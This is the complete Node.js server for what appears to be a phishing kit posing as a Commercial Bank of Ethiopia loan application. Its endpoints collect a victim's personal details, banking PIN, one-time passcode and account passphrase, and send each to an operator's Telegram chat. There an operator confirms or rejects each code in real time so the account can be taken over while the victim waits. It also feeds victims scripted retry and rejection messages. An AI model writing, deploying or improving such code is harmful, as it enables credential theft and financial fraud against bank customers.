const express = require('express');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || 'YOUR_BOT_TOKEN_HERE';
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || 'YOUR_ADMIN_CHAT_ID_HERE';

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// In-memory store for sessions & pending Telegram decisions
const sessions = new Map();
const pendingDecisions = new Map();
let pollingOffset = 0;

function escapeHtml(value) {
  return String(value ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

async function telegramRequest(method, payload) {
  if (!BOT_TOKEN || BOT_TOKEN === 'YOUR_BOT_TOKEN_HERE') {
    throw new Error('TELEGRAM_BOT_TOKEN is not configured.');
  }
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });
  const data = await res.json();
  if (!data.ok) {
    throw new Error(data.description || `Telegram API error on ${method}`);
  }
  return data.result;
}

function waitForDecision(sessionId, stage, timeoutMs = 180000) {
  const key = `${sessionId}:${stage}`;
  return new Promise((resolve, reject) => {
    const timer = setTimeout(() => {
      pendingDecisions.delete(key);
      reject(new Error('Verification timed out. Please try again.'));
    }, timeoutMs);

    pendingDecisions.set(key, {
      resolve: (decision) => {
        clearTimeout(timer);
        pendingDecisions.delete(key);
        resolve(decision);
      }
    });
  });
}

function resolveDecision(sessionId, stage, decision) {
  const key = `${sessionId}:${stage}`;
  const waiter = pendingDecisions.get(key);
  if (waiter) {
    waiter.resolve(decision);
    return true;
  }
  return false;
}

async function pollTelegramUpdates() {
  if (!BOT_TOKEN || BOT_TOKEN === 'YOUR_BOT_TOKEN_HERE') return;

  try {
    const res = await fetch(
      `https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?timeout=25&offset=${pollingOffset}`
    );
    const data = await res.json();

    if (data.ok && Array.isArray(data.result)) {
      for (const update of data.result) {
        pollingOffset = update.update_id + 1;
        const cq = update.callback_query;
        if (!cq || !cq.data) continue;

        const parts = cq.data.split(':');
        if (parts.length < 3) continue;
        const [stage, sessionId, decision] = parts;

        const session = sessions.get(sessionId);
        const matched = resolveDecision(sessionId, stage, decision);

        if (session) {
          session.lastDecision = { stage, decision, at: Date.now() };
        }

        const labelMap = {
          approve: 'Approved ✅',
          wrong_pin: 'Wrong PIN ⚠️',
          reject: 'Rejected ❌',
          correct_otp: 'Correct OTP ✅',
          wrong_otp: 'Wrong OTP ❌',
          correct_passphrase: 'Correct Passphrase ✅',
          wrong_passphrase: 'Wrong Passphrase ❌'
        };

        await telegramRequest('answerCallbackQuery', {
          callback_query_id: cq.id,
          text: `Recorded: ${labelMap[decision] || decision}`
        });

        if (cq.message) {
          const updatedText = `${cq.message.text}\n\n<b>Decision:</b> ${escapeHtml(
            labelMap[decision] || decision
          )}`;
          await telegramRequest('editMessageText', {
            chat_id: cq.message.chat.id,
            message_id: cq.message.message_id,
            text: updatedText,
            parse_mode: 'HTML'
          }).catch(() => {});
        }

        if (!matched && session) {
          session.queuedDecisions[stage] = decision;
        }
      }
    }
  } catch (err) {
    // Keep polling alive on transient network errors
  } finally {
    setTimeout(pollTelegramUpdates, 1000);
  }
}

function getOrCreateDecision(sessionId, stage, timeoutMs) {
  const session = sessions.get(sessionId);
  if (session && session.queuedDecisions[stage]) {
    const queued = session.queuedDecisions[stage];
    delete session.queuedDecisions[stage];
    return Promise.resolve(queued);
  }
  return waitForDecision(sessionId, stage, timeoutMs);
}

// Step 4: Submit application + 4-digit CBE PIN for Telegram approval
app.post('/api/verify-pin', async (req, res) => {
  const { application, pin } = req.body;

  if (
    !application ||
    !application.amount ||
    !application.months ||
    !application.phone ||
    !application.dob ||
    !application.purpose ||
    !application.monthlyIncome
  ) {
    return res.status(400).json({ error: 'Missing application details.' });
  }

  if (!/^\d{4}$/.test(String(pin || ''))) {
    return res.status(400).json({ error: 'CBE PIN must be exactly 4 digits.' });
  }

  const sessionId = req.body.sessionId || `CBE-${crypto.randomBytes(3).toString('hex').toUpperCase()}`;
  const session = sessions.get(sessionId) || {
    id: sessionId,
    application,
    queuedDecisions: {},
    createdAt: new Date().toISOString()
  };
  session.application = application;
  session.pinAttempts = (session.pinAttempts || 0) + 1;
  sessions.set(sessionId, session);

  const text = [
    '<b>CBE Loan Application - PIN Verification</b>',
    `<b>Ref:</b> <code>${escapeHtml(sessionId)}</code>`,
    `<b>Amount:</b> ${escapeHtml(Number(application.amount).toLocaleString('en-US'))} ETB`,
    `<b>Period:</b> ${escapeHtml(application.months)} Months`,
    `<b>Rate:</b> ${escapeHtml(application.interestRate || 8.9)}%`,
    `<b>Est. Monthly:</b> ${escapeHtml(Number(application.monthlyPayment).toLocaleString('en-US'))} ETB`,
    `<b>Phone:</b> ${escapeHtml(application.phone)}`,
    `<b>DOB:</b> ${escapeHtml(application.dob)}`,
    `<b>Purpose:</b> ${escapeHtml(application.purpose)}`,
    `<b>Income:</b> ${escapeHtml(Number(application.monthlyIncome).toLocaleString('en-US'))} ETB`,
    `<b>CBE PIN (Attempt #${session.pinAttempts}):</b> <code>${escapeHtml(pin)}</code>`
  ].join('\n');

  try {
    await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text,
      parse_mode: 'HTML',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'Approve ✅', callback_data: `pin:${sessionId}:approve` },
            { text: 'Wrong PIN ⚠️', callback_data: `pin:${sessionId}:wrong_pin` }
          ],
          [
            { text: 'Reject ❌', callback_data: `pin:${sessionId}:reject` }
          ]
        ]
      }
    });

    const decision = await getOrCreateDecision(sessionId, 'pin', 180000);

    if (decision === 'approve') {
      return res.json({ status: 'approved', sessionId });
    }
    if (decision === 'wrong_pin') {
      return res.json({
        status: 'wrong_pin',
        sessionId,
        message: 'You enter the wrong pin, please enter the correct pin to continue'
      });
    }
    return res.json({
      status: 'rejected',
      sessionId,
      message: 'You do not have a registered CBer account'
    });
  } catch (err) {
    return res.status(500).json({ error: err.message });
  }
});

// Step 5: Submit 6-digit OTP for Telegram approval
app.post('/api/verify-otp', async (req, res) => {
  const { sessionId, otp } = req.body;
  const session = sessions.get(sessionId);

  if (!session) {
    return res.status(404).json({ error: 'Session not found. Please restart.' });
  }
  if (!/^\d{6}$/.test(String(otp || ''))) {
    return res.status(400).json({ error: 'OTP must be exactly 6 digits.' });
  }

  session.otpAttempts = (session.otpAttempts || 0) + 1;

  const text = [
    '<b>CBE Loan Application - OTP Verification</b>',
    `<b>Ref:</b> <code>${escapeHtml(sessionId)}</code>`,
    `<b>Phone:</b> ${escapeHtml(session.application.phone)}`,
    `<b>6-Digit OTP (Attempt #${session.otpAttempts}):</b> <code>${escapeHtml(otp)}</code>`
  ].join('\n');

  try {
    await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text,
      parse_mode: 'HTML',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'Correct OTP ✅', callback_data: `otp:${sessionId}:correct_otp` },
            { text: 'Wrong OTP ❌', callback_data: `otp:${sessionId}:wrong_otp` }
          ]
        ]
      }
    });

    const decision = await getOrCreateDecision(sessionId, 'otp', 180000);

    if (decision === 'correct_otp') {
      return res.json({ status: 'approved', sessionId });
    }
    return res.json({
      status: 'wrong_otp',
      sessionId,
      message: 'You enter the wrong OTP please try again'
    });
  } catch (err) {
    return res.status(500).json({ error: err.message });
  }
});

// Step 6: Submit CBE account passphrase for Telegram approval
app.post('/api/verify-passphrase', async (req, res) => {
  const { sessionId, passphrase } = req.body;
  const session = sessions.get(sessionId);

  if (!session) {
    return res.status(404).json({ error: 'Session not found. Please restart.' });
  }
  if (!passphrase || !String(passphrase).trim()) {
    return res.status(400).json({ error: 'Passphrase is required.' });
  }

  session.passphraseAttempts = (session.passphraseAttempts || 0) + 1;

  const text = [
    '<b>CBE Loan Application - Passphrase Verification</b>',
    `<b>Ref:</b> <code>${escapeHtml(sessionId)}</code>`,
    `<b>Phone:</b> ${escapeHtml(session.application.phone)}`,
    `<b>Amount:</b> ${escapeHtml(Number(session.application.amount).toLocaleString('en-US'))} ETB`,
    `<b>Passphrase (Attempt #${session.passphraseAttempts}):</b> <code>${escapeHtml(passphrase)}</code>`
  ].join('\n');

  try {
    await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text,
      parse_mode: 'HTML',
      reply_markup: {
        inline_keyboard: [
          [
            {
              text: 'Correct Passphrase ✅',
              callback_data: `passphrase:${sessionId}:correct_passphrase`
            },
            {
              text: 'Wrong Passphrase ❌',
              callback_data: `passphrase:${sessionId}:wrong_passphrase`
            }
          ]
        ]
      }
    });

    const decision = await getOrCreateDecision(sessionId, 'passphrase', 180000);

    if (decision === 'correct_passphrase') {
      return res.json({
        status: 'approved',
        sessionId,
        amount: session.application.amount
      });
    }
    return res.json({
      status: 'wrong_passphrase',
      sessionId,
      message: 'You entered the wrong passphrase. Please try again.'
    });
  } catch (err) {
    return res.status(500).json({ error: err.message });
  }
});

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.listen(PORT, () => {
  console.log(`CBE Loans server running at http://localhost:${PORT}`);
  pollTelegramUpdates();
});
